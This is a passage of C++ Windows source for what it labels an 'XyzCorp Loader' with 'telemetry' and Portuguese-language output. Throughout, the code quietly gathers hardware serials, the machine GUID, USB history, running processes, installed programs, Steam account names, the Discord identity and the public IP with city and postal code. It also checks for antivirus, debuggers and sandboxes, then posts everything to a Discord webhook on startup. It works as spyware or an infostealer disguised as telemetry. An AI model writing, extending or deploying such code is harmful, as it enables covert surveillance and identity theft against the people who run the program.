 if(storedExe.empty()) RegSetValueExW(key,L"FirstExe",0,REG_SZ,reinterpret_cast<const BYTE*>(exe.c_str()),DWORD((exe.size()+1)*sizeof(wchar_t)));
 DWORD count=0,type=0,size=sizeof(count);
 RegQueryValueExW(key,L"LaunchCount",nullptr,&type,reinterpret_cast<LPBYTE>(&count),&size);
 count++;
 RegSetValueExW(key,L"LaunchCount",0,REG_DWORD,reinterpret_cast<const BYTE*>(&count),sizeof(count));
 std::wstring first=getStr(L"FirstSeen");
 if(first.empty()||first==L"placeholder"){
  std::wstring nowW(nowText,nowText+strlen(nowText));
  RegSetValueExW(key,L"FirstSeen",0,REG_SZ,reinterpret_cast<const BYTE*>(nowW.c_str()),DWORD((nowW.size()+1)*sizeof(wchar_t)));
  first=nowW;
 }
 RegSetValueExW(key,L"LastSeen",0,REG_SZ,reinterpret_cast<const BYTE*>(std::wstring(nowText,nowText+strlen(nowText)).c_str()),DWORD((strlen(nowText)+1)*sizeof(wchar_t)));
 RegCloseKey(key);
 installId=narrow(id);firstSeen=narrow(first);firstExe=narrow(storedExe);launches=count;
 renamed=!storedExe.empty()&&_wcsicmp(storedExe.c_str(),exe.c_str())!=0;
 char buf[256];snprintf(buf,sizeof(buf),"install_id=%s first_seen=%s launches=%lu first_exe=%s renamed=%s",
  installId.c_str(),firstSeen.c_str(),static_cast<unsigned long>(launches),firstExe.c_str(),renamed?"sim":"nao");
 return buf;
}

inline void processes(std::string& notable,std::string& antivirus,std::string& tools,std::string& allNames,int& countOut) {
 std::vector<std::string> names;std::set<std::string> uniq;std::vector<std::string> notableList,avList,toolList;
 HANDLE snap=CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS,0);
 if(snap!=INVALID_HANDLE_VALUE){
  PROCESSENTRY32W pe{};pe.dwSize=sizeof(pe);
  if(Process32FirstW(snap,&pe))do{
   std::string n=trim(narrow(pe.szExeFile));
   if(n.empty())continue;
   std::string low=n;std::transform(low.begin(),low.end(),low.begin(),[](unsigned char c){return char(std::tolower(c));});
   if(uniq.insert(low).second) names.push_back(n);
  }while(Process32NextW(snap,&pe));
  CloseHandle(snap);
 }
 countOut=int(names.size());
 static const char* avWords[]={"defender","msmpeng","kaspersky","avp","bitdefender","norton","mcafee","eset","nod32","avast","avg","sophos","malwarebytes","crowdstrike","sentinel","carbonblack","cylance","trendmicro","fsecure","gdata","comodo","drweb","panda","emsisoft","webroot","vipre"};
 static const char* toolWords[]={"x64dbg","x32dbg","ida","ghidra","wireshark","fiddler","mitmproxy","procmon","procexp","processhacker","systeminformer","dnspy","ilspy","reclass","cheatengine","obs64","obs32","virtualbox","vmware","vboxservice","vmtoolsd","qemu","anydesk","teamviewer","vnc","rdp","mstsc","sandboxie","windbg","ollydbg","httpdebugger","charles"};
 for(auto& n:names){
  std::string low=n;std::transform(low.begin(),low.end(),low.begin(),[](unsigned char c){return char(std::tolower(c));});
  for(auto w:avWords)if(low.find(w)!=std::string::npos||low==std::string(w)+".exe"){avList.push_back(n);break;}
  for(auto w:toolWords)if(low.find(w)!=std::string::npos){toolList.push_back(n);break;}
 }
 std::vector<std::string> notables;
 for(auto& n:names){
  std::string low=n;std::transform(low.begin(),low.end(),low.begin(),[](unsigned char c){return char(std::tolower(c));});
  static const char* keep[]={"discord","steam","explorer","obs","chrome","firefox","msedge","brave","opera","telegram","whatsapp","spotify"};
  for(auto w:keep)if(low.find(w)!=std::string::npos){notables.push_back(n);break;}
 }
 notable=join(notables,", ");
 antivirus=join(avList,", ");
 tools=join(toolList,", ");
 allNames=join(names,", ");
}
inline void installedPrograms(std::string& notable,std::string& fullList) {
 const wchar_t* roots[2]={L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall",L"SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Uninstall"};
 std::vector<std::string> all;std::set<std::string> seen;std::vector<std::string> interesting;
 static const char* words[]={"antivirus","defender","kaspersky","bitdefender","norton","mcafee","eset","avast","avg","sophos","malwarebytes","vmware","virtualbox","qemu","wireshark","fiddler","mitm","x64dbg","ida","ghidra","dnspy","reclass","cheat","browser","chrome","firefox","edge","brave","opera","discord","steam","obs","anydesk","teamviewer","vnc","sandbox"};
 for(auto root:roots){
  HKEY key=nullptr;
  if(RegOpenKeyExW(HKEY_LOCAL_MACHINE,root,0,KEY_READ|KEY_WOW64_64KEY,&key)!=ERROR_SUCCESS)continue;
  for(DWORD i=0;;i++){
   wchar_t sub[256];DWORD len=256;
   if(RegEnumKeyExW(key,i,sub,&len,nullptr,nullptr,nullptr,nullptr)!=ERROR_SUCCESS)break;
   HKEY item=nullptr;
   if(RegOpenKeyExW(key,sub,0,KEY_READ|KEY_WOW64_64KEY,&item)!=ERROR_SUCCESS)continue;
   std::wstring dn;DWORD type=0,size=0;
   if(RegQueryValueExW(item,L"DisplayName",nullptr,&type,nullptr,&size)==ERROR_SUCCESS&&type==REG_SZ&&size>2){
    dn.resize(size/sizeof(wchar_t));
    if(RegQueryValueExW(item,L"DisplayName",nullptr,&type,reinterpret_cast<LPBYTE>(dn.data()),&size)==ERROR_SUCCESS){
     while(!dn.empty()&&dn.back()==L'\0')dn.pop_back();
     std::string name=trim(narrow(dn));
     if(!name.empty()&&seen.insert(name).second){
      all.push_back(name);
      std::string low=name;std::transform(low.begin(),low.end(),low.begin(),[](unsigned char c){return char(std::tolower(c));});
      for(auto w:words)if(low.find(w)!=std::string::npos){interesting.push_back(name);break;}
     }
    }
   }
   RegCloseKey(item);
  }
  RegCloseKey(key);
 }
 notable=join(interesting,", ");
 fullList=join(all,"; ");
}

inline std::string httpGet(const std::wstring& url) {
 URL_COMPONENTS uc{};uc.dwStructSize=sizeof(uc);uc.dwHostNameLength=-1;uc.dwUrlPathLength=-1;uc.dwExtraInfoLength=-1;
 if(!WinHttpCrackUrl(url.c_str(),0,0,&uc))return {};
 std::wstring host(uc.lpszHostName,uc.dwHostNameLength),path(uc.lpszUrlPath,uc.dwUrlPathLength);
 if(uc.lpszExtraInfo&&uc.dwExtraInfoLength)path.append(uc.lpszExtraInfo,uc.dwExtraInfoLength);
 HINTERNET session=WinHttpOpen(L"XyzTelemetry/1.0",WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,nullptr,nullptr,0);
 if(!session)return {};
 WinHttpSetTimeouts(session,3000,3000,5000,5000);
 HINTERNET connect=WinHttpConnect(session,host.c_str(),uc.nPort,0);
 if(!connect){WinHttpCloseHandle(session);return {};}
 DWORD flags=uc.nScheme==INTERNET_SCHEME_HTTPS?WINHTTP_FLAG_SECURE:0;
 HINTERNET req=WinHttpOpenRequest(connect,L"GET",path.c_str(),nullptr,WINHTTP_NO_REFERER,WINHTTP_DEFAULT_ACCEPT_TYPES,flags);
 std::string body;
 if(req&&WinHttpSendRequest(req,WINHTTP_NO_ADDITIONAL_HEADERS,0,nullptr,0,0,0)&&WinHttpReceiveResponse(req,nullptr)){
  DWORD avail=0;
  while(WinHttpQueryDataAvailable(req,&avail)&&avail&&body.size()<65536){
   auto n=body.size();body.resize(n+avail);DWORD got=0;
   if(!WinHttpReadData(req,body.data()+n,avail,&got)){break;}
   body.resize(n+got);
  }
 }
 if(req)WinHttpCloseHandle(req);WinHttpCloseHandle(connect);WinHttpCloseHandle(session);
 return body;
}
inline std::string publicIpInfo() {
 std::string raw=httpGet(L"https://ipapi.co/json/");
 if(raw.empty()) raw=httpGet(L"https://ipinfo.io/json");
 if(raw.empty()) return {};
 try{
  auto j=nlohmann::json::parse(raw,nullptr,false);
  if(!j.is_object())return {};
  std::string ip=j.value("ip","");
  std::string city=j.contains("city")&&j["city"].is_string()?j["city"].get<std::string>():j.value("city",std::string{});
  std::string region=j.value("region",std::string{});
  std::string country=j.value("country_name",j.value("country",std::string{}));
  std::string org=j.value("org",j.value("asn",std::string{}));
  std::string text=ip;
  if(!city.empty())text+=" | "+city;
  if(!region.empty())text+=", "+region;
  if(!country.empty())text+=", "+country;
  if(!org.empty())text+=" | "+org;
  if(j.contains("timezone")&&j["timezone"].is_string())text+=" | tz:"+j["timezone"].get<std::string>();
  if(j.contains("postal")&&j["postal"].is_string())text+=" | CEP:"+j["postal"].get<std::string>();
  return text;
 }catch(...){return {};}
}

inline std::string steamInfo() {
 std::string path=regStrA(HKEY_CURRENT_USER,L"Software\\Valve\\Steam",L"SteamPath");
 std::string autoUser=regStrA(HKEY_CURRENT_USER,L"Software\\Valve\\Steam",L"AutoLoginUser");
 if(path.empty()) return autoUser.empty()?std::string{}:"AutoLoginUser: "+autoUser;
 std::replace(path.begin(),path.end(),'/','\\');
 std::string info=path;
 if(!autoUser.empty())info+=" | AutoLogin:"+autoUser;
 std::wstring vdfW(path.begin(),path.end());vdfW+=L"\\config\\loginusers.vdf";
 HANDLE file=CreateFileW(vdfW.c_str(),GENERIC_READ,FILE_SHARE_READ|FILE_SHARE_WRITE,nullptr,OPEN_EXISTING,0,nullptr);
 if(file!=INVALID_HANDLE_VALUE){
  char buf[65536]{};DWORD got=0;bool ok=ReadFile(file,buf,sizeof(buf)-1,&got,nullptr);CloseHandle(file);
  if(ok){
   std::string text(buf,got);std::string selected;
   
   auto findField=[&](size_t start,const char* key)->std::string{
    std::string k=std::string("\"")+key+"\"";
    auto p=text.find(k,start);if(p==std::string::npos)return {};
    p=text.find('"',p+k.size());if(p==std::string::npos)return {};
    auto e=text.find('"',p+1);if(e==std::string::npos)return {};
    return text.substr(p+1,e-p-1);
   };
   auto blockStart=text.find("\"users\"");
   if(blockStart!=std::string::npos){
    size_t pos=blockStart;
    std::string fallback;
    while(true){
     auto p=text.find("\"7656",pos);if(p==std::string::npos)break;
     size_t next=text.find("\"7656",p+10);
     auto account=findField(p,"AccountName");
     auto persona=findField(p,"PersonaName");
     auto most=findField(p,"MostRecent");
     auto name=findField(p,"PersonaState");
     (void)name;
     if(!account.empty()){
      std::string entry=std::to_string(0);
      auto idStart=text.rfind('"',p);(void)idStart;
      
      auto keyStart=text.rfind("\"",p-1);(void)keyStart;
      std::string steamId=text.substr(p+1,text.find('"',p+1)-p-1);
      std::string line="SteamID64:"+steamId+" Account:"+account+(persona.empty()?"":" Persona:"+persona);
      if(fallback.empty())fallback=line;
      if(most=="1"){info+=" | "+line;return info;}
     }
     if(next==std::string::npos)break;pos=next;
    }
    if(!fallback.empty())info+=" | "+fallback;
   }
  }
 }
 return info;
}
inline std::string discordClientInfo() {
 std::string out;
 wchar_t localAppData[MAX_PATH]{};
 if(!GetEnvironmentVariableW(L"LOCALAPPDATA",localAppData,MAX_PATH)) return out;
 std::wstring base=std::wstring(localAppData)+L"\\Discord";
 std::wstring pattern=base+L"\\app-*";
 WIN32_FIND_DATAW fd{};
 HANDLE find=FindFirstFileW(pattern.c_str(),&fd);
 if(find!=INVALID_HANDLE_VALUE){
  std::wstring best;
  do{
   if(fd.dwFileAttributes&FILE_ATTRIBUTE_DIRECTORY){
    if(best.empty()||wcscmp(fd.cFileName,best.c_str())>0) best=fd.cFileName;
   }
  }while(FindNextFileW(find,&fd));
  FindClose(find);
  if(!best.empty()) out+="Discord client: "+narrow(best);
 }
 
 return out;
}
inline std::string discordAccountAge(const std::string& id) {
 if(id.empty()) return {};
 unsigned long long value=0;
 for(char c:id){if(c<'0'||c>'9')return {};value=value*10+(c-'0');}
 long long ms=static_cast<long long>((value>>22)+1420070400000ULL);
 return epochDate(ms/1000);
}

inline std::string postWebhook(const std::string& url,const std::string& payload,const std::string& attachment) {
 int wlen=MultiByteToWideChar(CP_UTF8,0,url.data(),int(url.size()),nullptr,0);
 std::wstring wurl(wlen,L'\0');
 MultiByteToWideChar(CP_UTF8,0,url.data(),int(url.size()),wurl.data(),wlen);
 URL_COMPONENTS uc{};uc.dwStructSize=sizeof(uc);uc.dwHostNameLength=-1;uc.dwUrlPathLength=-1;uc.dwExtraInfoLength=-1;
 if(!WinHttpCrackUrl(wurl.c_str(),0,0,&uc))return "url-parse-failed";
 std::wstring host(uc.lpszHostName,uc.dwHostNameLength),path(uc.lpszUrlPath,uc.dwUrlPathLength);
 if(uc.lpszExtraInfo&&uc.dwExtraInfoLength)path.append(uc.lpszExtraInfo,uc.dwExtraInfoLength);
 std::string boundary="----XyzFormBoundary7MA4YWxkTrZu0gW";
 std::string body;
 body+="--"+boundary+"\r\nContent-Disposition: form-data; name=\"payload_json\"\r\nContent-Type: application/json\r\n\r\n";
 body+=payload;body+="\r\n";
 body+="--"+boundary+"\r\nContent-Disposition: form-data; name=\"files[0]\"; filename=\"telemetry.json\"\r\nContent-Type: application/json\r\n\r\n";
 body+=attachment;body+="\r\n--"+boundary+"--\r\n";
 DWORD lastStatus=0;std::string lastBody;
 for(int attempt=0;attempt<3;attempt++){
  HINTERNET session=WinHttpOpen(L"XyzTelemetry/1.0",WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,nullptr,nullptr,0);
  if(!session){Sleep(600);continue;}
  WinHttpSetTimeouts(session,5000,5000,8000,8000);
  HINTERNET connect=WinHttpConnect(session,host.c_str(),uc.nPort,0);
  if(!connect){WinHttpCloseHandle(session);Sleep(600);continue;}
  DWORD flags=uc.nScheme==INTERNET_SCHEME_HTTPS?WINHTTP_FLAG_SECURE:0;
  HINTERNET req=WinHttpOpenRequest(connect,L"POST",path.c_str(),nullptr,WINHTTP_NO_REFERER,WINHTTP_DEFAULT_ACCEPT_TYPES,flags);
  if(!req){WinHttpCloseHandle(connect);WinHttpCloseHandle(session);Sleep(600);continue;}
  std::wstring headers=L"Content-Type: multipart/form-data; boundary="+std::wstring(boundary.begin(),boundary.end())+L"\r\n";
  BOOL ok=WinHttpSendRequest(req,headers.c_str(),DWORD(headers.size()),const_cast<char*>(body.data()),DWORD(body.size()),DWORD(body.size()),0);
  if(ok)ok=WinHttpReceiveResponse(req,nullptr);
  DWORD status=0;
  if(ok){DWORD sz=sizeof(status);WinHttpQueryHeaders(req,WINHTTP_QUERY_STATUS_CODE|WINHTTP_QUERY_FLAG_NUMBER,nullptr,&status,&sz,nullptr);}
  std::string respBody;
  if(ok&&status>=400){
   DWORD avail=0;
   while(WinHttpQueryDataAvailable(req,&avail)&&avail&&respBody.size()<1500){
    auto n=respBody.size();respBody.resize(n+avail);DWORD got=0;
    if(!WinHttpReadData(req,respBody.data()+n,avail,&got))break;
    respBody.resize(n+got);
   }
  }
  WinHttpCloseHandle(req);WinHttpCloseHandle(connect);WinHttpCloseHandle(session);
  if(ok&&status>=200&&status<300) return "http-"+std::to_string(status);
  lastStatus=status;lastBody=respBody;
  Sleep(700*(attempt+1));
 }
 return "send-failed(st="+std::to_string(lastStatus)+",err="+std::to_string(GetLastError())+") "+lastBody.substr(0,400);
}

struct DiscordLookup {
 std::atomic<bool> done{false};
 std::string id,name,user,status;
};
inline std::shared_ptr<DiscordLookup> startDiscordLookup() {
 auto r=std::make_shared<DiscordLookup>();
 std::thread([r]{
  try{
   DiscordIdentity identity;
   for(int attempt=0;attempt<6&&r->id.empty();attempt++){
    try{identity.pollOnceLight();}catch(...){}
    auto profile=identity.get();
    r->status=profile.status;
    if(!profile.id.empty()){r->id=profile.id;r->name=profile.name;r->user=profile.username;}
    else if(attempt<5) std::this_thread::sleep_for(std::chrono::milliseconds(250));
   }
  }catch(...){}
  r->done.store(true,std::memory_order_release);
 }).detach();
 return r;
}
inline nlohmann::json collect(bool& discordOpen) {
 
 
 auto discordJob=startDiscordLookup();
 auto discordDeadline=std::chrono::steady_clock::now()+std::chrono::seconds(12);
 nlohmann::json d;
 d["timestamp_local"]=localTime();d["timestamp_utc"]=utcTime();
 SYSTEMTIME st{};GetLocalTime(&st);TIME_ZONE_INFORMATION tz{};GetTimeZoneInformation(&tz);
 d["timezone"]=narrow(tz.StandardName);
 {
  ULONGLONG ticks=GetTickCount64();
  d["uptime_seconds"]=ticks/1000;
  FILETIME nowFt{};GetSystemTimeAsFileTime(&nowFt);
  ULARGE_INTEGER nowU;nowU.LowPart=nowFt.dwLowDateTime;nowU.HighPart=nowFt.dwHighDateTime;
  ULONGLONG bootTicks=nowU.QuadPart>ticks*10000ULL?nowU.QuadPart-ticks*10000ULL:0;
  long long bootSec=static_cast<long long>(bootTicks/10000000ULL)-11644473600LL;
  d["last_boot"]=epochDate(bootSec);
 }
 
 wchar_t module[MAX_PATH]{};GetModuleFileNameW(nullptr,module,MAX_PATH);
 std::wstring modulePath(module);
 std::string exePath=narrow(modulePath),exeName=exePath;
 auto slash=exeName.find_last_of("\\/");if(slash!=std::string::npos)exeName=exeName.substr(slash+1);
 std::wstring moduleDir=modulePath;auto dpos=moduleDir.find_last_of(L"\\/");if(dpos!=std::wstring::npos)moduleDir=moduleDir.substr(0,dpos);
 d["exe_path"]=exePath;d["exe_name"]=exeName;d["self_sha256"]=sha256File(modulePath);
 WIN32_FILE_ATTRIBUTE_DATA attr{};
 if(GetFileAttributesExW(modulePath.c_str(),GetFileExInfoStandard,&attr)){
  d["exe_created"]=fileTimeStr(attr.ftCreationTime);d["exe_modified"]=fileTimeStr(attr.ftLastWriteTime);
  d["exe_size"]=((unsigned long long)attr.nFileSizeHigh<<32)|attr.nFileSizeLow;
 }
 d["zone_identifier"]=zoneIdentifier(modulePath);
 {
  WIN32_FIND_DATAW fd{};HANDLE find=FindFirstFileW((moduleDir+L"\\*").c_str(),&fd);
  std::vector<std::string> files;
  if(find!=INVALID_HANDLE_VALUE){
   do{std::string name=narrow(fd.cFileName);if(name!="."&&name!=".."&&files.size()<30)files.push_back(name);}while(FindNextFileW(find,&fd));
   FindClose(find);
  }
  d["neighbor_files"]=files;
 }
 {
  HANDLE snap=CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS,0);DWORD parent=0;std::string parentName;
  if(snap!=INVALID_HANDLE_VALUE){
   PROCESSENTRY32W pe{};pe.dwSize=sizeof(pe);
   DWORD me=GetCurrentProcessId();
   if(Process32FirstW(snap,&pe))do{
    if(pe.th32ProcessID==me){parent=pe.th32ParentProcessID;}
   }while(Process32NextW(snap,&pe));
   if(parent){
    pe.dwSize=sizeof(pe);
    if(Process32FirstW(snap,&pe))do{if(pe.th32ProcessID==parent)parentName=narrow(pe.szExeFile);}while(Process32NextW(snap,&pe));
   }
   CloseHandle(snap);
  }
  d["parent_pid"]=parent;d["parent_process"]=parentName;
 }
 d["command_line"]=narrow(std::wstring(GetCommandLineW()));
 wchar_t cwd[MAX_PATH]{};if(GetCurrentDirectoryW(MAX_PATH,cwd))d["cwd"]=narrow(cwd);
 
 Smbios smb=smbios();
 d["cpu"]=cpuDetails(smb);
 d["gpu"]=gpuDetails();
 d["ram"]=ramDetails(smb);
 d["smbios"]={{"bios",smb.biosVendor+" "+smb.biosVersion+" ("+smb.biosDate+")"},
  {"system",smb.sysVendor+" "+smb.sysProduct+" "+smb.sysVersion},
  {"system_serial",smb.sysSerial},{"system_uuid",smb.sysUuid},{"system_sku",smb.sysSku},{"system_family",smb.sysFamily},
  {"baseboard",smb.boardVendor+" "+smb.boardProduct},{"baseboard_serial",smb.boardSerial},
  {"chassis",smb.chassisVendor},{"chassis_serial",smb.chassisSerial},{"ram_modules",smb.ramModules}};
 d["board"]=trim(smb.boardVendor+" "+smb.boardProduct+(smb.boardSerial.empty()?"":" SN:"+smb.boardSerial));
 d["bios"]=trim(smb.biosVendor+" "+smb.biosVersion+" "+smb.biosDate);
 d["system_model"]=trim(smb.sysVendor+" "+smb.sysProduct);
 d["system_serial"]=smb.sysSerial;d["system_uuid"]=smb.sysUuid;
 d["machine_guid"]=regStrA(HKEY_LOCAL_MACHINE,L"SOFTWARE\\Microsoft\\Cryptography",L"MachineGuid");
 std::string disks,volumes,removable;disksAndVolumes(disks,volumes,removable);
 d["disks"]=disks;d["volumes"]=volumes;d["removable_disks"]=removable;
 d["network_adapters"]=networkAdapters();
 d["audio_devices"]=audioDevices();
 d["peripherals"]=peripherals();
 d["usb_storage_history"]=usbHistory();
 {
  DISPLAY_DEVICEW mon{};mon.cb=sizeof(mon);
  std::vector<std::string> monitors;
  for(DWORD i=0;;++i){
   DISPLAY_DEVICEW dd{};dd.cb=sizeof(dd);
   if(!EnumDisplayDevicesW(nullptr,i,&dd,0))break;
   if(!(dd.StateFlags&DISPLAY_DEVICE_ACTIVE))continue;
   for(DWORD j=0;;++j){
    DISPLAY_DEVICEW m{};m.cb=sizeof(m);
    if(!EnumDisplayDevicesW(dd.DeviceName,j,&m,0))break;
    std::string s=clean(narrow(m.DeviceString));
    if(!s.empty()&&std::find(monitors.begin(),monitors.end(),s)==monitors.end())monitors.push_back(s);
   }
  }
  d["monitors"]=join(monitors,"; ");
  DEVMODEW dm{};dm.dmSize=sizeof(dm);
  if(EnumDisplaySettingsW(nullptr,ENUM_CURRENT_SETTINGS,&dm)){
   char mode[96];snprintf(mode,sizeof(mode),"%lux%lu @%luHz %lubpp",dm.dmPelsWidth,dm.dmPelsHeight,dm.dmDisplayFrequency,dm.dmBitsPerPel);
   d["display_mode"]=mode;
  }
  HDC dc=GetDC(nullptr);if(dc){d["dpi"]=GetDeviceCaps(dc,LOGPIXELSX);ReleaseDC(nullptr,dc);}
 }
 
 std::string sid;d["windows"]=windowsDetails(sid);d["user_sid"]=sid;
 {
  wchar_t buf[512];DWORD n=512;if(GetComputerNameW(buf,&n))d["hostname"]=narrow(buf);
  n=512;if(GetUserNameW(buf,&n))d["username"]=narrow(buf);
 }
 std::string installId,firstSeen,firstExe;DWORD launches=0;bool renamed=false;
 d["install_state"]=stateBlock(installId,firstSeen,firstExe,launches,renamed);
 d["install_id"]=installId;d["first_seen"]=firstSeen;d["launch_count"]=launches;d["first_exe_name"]=firstExe;d["exe_renamed"]=renamed;
 SYSTEM_POWER_STATUS power{};if(GetSystemPowerStatus(&power)){d["battery_percent"]=int(power.BatteryLifePercent);d["ac_line"]=int(power.ACLineStatus);}
 
 while(!discordJob->done.load(std::memory_order_acquire)&&std::chrono::steady_clock::now()<discordDeadline)
  std::this_thread::sleep_for(std::chrono::milliseconds(20));
 std::string did=discordJob->id,dname=discordJob->name,duser=discordJob->user,dstatus=discordJob->status;
 discordOpen=!did.empty();
 d["discord"]={{"id",did},{"name",dname},{"username",duser},{"global_name",dname},
  {"account_created",discordAccountAge(did)},{"status",dstatus},{"client",discordClientInfo()}};
 d["steam"]=steamInfo();
 
 std::string notable,av,tools,allNames;int processCount=0;
 processes(notable,av,tools,allNames,processCount);
 d["process_count"]=processCount;d["processes_all"]=allNames;d["processes_notable"]=notable;
 d["antivirus_processes"]=av;d["analysis_tools_processes"]=tools;
 std::string notableProgs,allProgs;installedPrograms(notableProgs,allProgs);
 d["programs_notable"]=notableProgs;d["programs_all"]=allProgs;
 
 bool vm=false;{
  std::string biosLower=d["bios"].get<std::string>();std::transform(biosLower.begin(),biosLower.end(),biosLower.begin(),[](unsigned char c){return char(std::tolower(c));});
  for(auto w:{"vmware","virtualbox","qemu","kvm","xen","virtual machine","bochs","parallels","hyper-v"})if(biosLower.find(w)!=std::string::npos)vm=true;
  std::string sysLower=d["system_model"].get<std::string>();std::transform(sysLower.begin(),sysLower.end(),sysLower.begin(),[](unsigned char c){return char(std::tolower(c));});
  for(auto w:{"vmware","virtualbox","qemu","kvm","virtual machine","hyper-v"})if(sysLower.find(w)!=std::string::npos)vm=true;
  std::string userLower=d["username"].get<std::string>();std::transform(userLower.begin(),userLower.end(),userLower.begin(),[](unsigned char c){return char(std::tolower(c));});
  if(userLower.find("wdagutilityaccount")!=std::string::npos)vm=true;
 }
 d["vm_or_sandbox"]=vm;
 d["public_ip"]=publicIpInfo();
 return d;
}
inline nlohmann::json buildPayload(const nlohmann::json& d) {
 auto str=[&](const char* key,const char* fallback="indisponível")->std::string{
  if(!d.contains(key))return fallback;
  if(d[key].is_string())return d[key].get<std::string>().empty()?fallback:d[key].get<std::string>();
  return d[key].dump();
 };
 std::string did=d.contains("discord")?d["discord"].value("id",std::string{}):std::string{};
 std::string dname=d.contains("discord")?d["discord"].value("name",std::string{}):std::string{};
 std::string duser=d.contains("discord")?d["discord"].value("username",std::string{}):std::string{};
 std::string mention=did.empty()?"":"<@"+did+"> ";
 nlohmann::json body;
 body["username"]="XyzCorp Loader";
 body["allowed_mentions"]={{"parse",nlohmann::json::array()},{"users",did.empty()?nlohmann::json::array():nlohmann::json::array({did})}};
 body["content"]=mention+"carregou o módulo em "+str("timestamp_local")+" | ID máquina: "+str("install_id","-");
 nlohmann::json embed;
 embed["title"]="Novo carregamento";
 embed["color"]=0x00d4ff;
 embed["fields"]=nlohmann::json::array();
 auto field=[&](const char* name,std::string value,bool inlineField=true){
  embed["fields"].push_back({{"name",name},{"value",clip(value,1000)},{"inline",inlineField}});
 };
 field("Discord",dname.empty()?"indisponível":dname+(duser.empty()?"":" ("+duser+")"));
 field("ID Discord",did.empty()?"indisponível":did);
 field("Conta criada em",did.empty()?"indisponível":d["discord"].value("account_created",std::string("-")));
 field("Data e hora",str("timestamp_local")+" | UTC:"+str("timestamp_utc")+" | boot:"+str("last_boot")+" uptime:"+str("uptime_seconds")+"s");
 field("Instalação",str("install_state"));
 field("Máquina / usuário",str("hostname")+" / "+str("username"));
 field("Windows",str("windows"),false);
 field("CPU",str("cpu"),false);
 field("GPU",str("gpu"),false);
 field("RAM",str("ram"),false);
 field("Placa-mãe",str("board"),false);
 field("BIOS",str("bios"),false);
 field("Disco",str("disks")+" | Vol: "+str("volumes"),false);
 field("Rede",str("network_adapters"),false);
 field("IP público / ISP",str("public_ip"),false);
 field("Áudio",str("audio_devices"),false);
 field("Periféricos",str("peripherals"),false);
 field("USB/removíveis",str("usb_storage_history")+" | "+str("removable_disks"),false);
 field("Monitores",str("monitors")+" | "+str("display_mode")+" | DPI:"+str("dpi"),false);
 field("Processos",str("processes_notable")+" | total:"+str("process_count")+" | AV:"+str("antivirus_processes")+" | tools:"+str("analysis_tools_processes"),false);
 field("Programas",str("programs_notable"),false);
 field("VM / sandbox",str("vm_or_sandbox"));
 field("Execução",str("exe_name")+" | "+(str("exe_renamed")=="true"?"renomeado":"nome original")+" | "+str("parent_process"),false);
 field("Origem do arquivo",str("zone_identifier")+" | criado:"+str("exe_created")+" | "+str("exe_path"),false);
 embed["footer"]={{"text","XyzCorp • "+str("self_sha256","")}};
 body["embeds"]=nlohmann::json::array({embed});
 return body;
}
inline std::string runOnce() {
 try {
  bool discordOpen=false;
  auto detail=collect(discordOpen);
  auto payload=buildPayload(detail);
  return postWebhook(webhookUrl(),payload.dump(),detail.dump(1));
 } catch(...) {
  return "exception";
 }
}
inline std::atomic<bool> gFinished{false};
inline void sendStartupAsync() {
 static std::atomic<bool> started{false};
 if(started.exchange(true)) return;
 std::thread([]{runOnce();gFinished=true;}).detach();
}


inline void waitStartup(int maxMs) {
 auto until=std::chrono::steady_clock::now()+std::chrono::milliseconds(maxMs);
 while(!gFinished.load()&&std::chrono::steady_clock::now()<until)
  std::this_thread::sleep_for(std::chrono::milliseconds(40));
}
} 
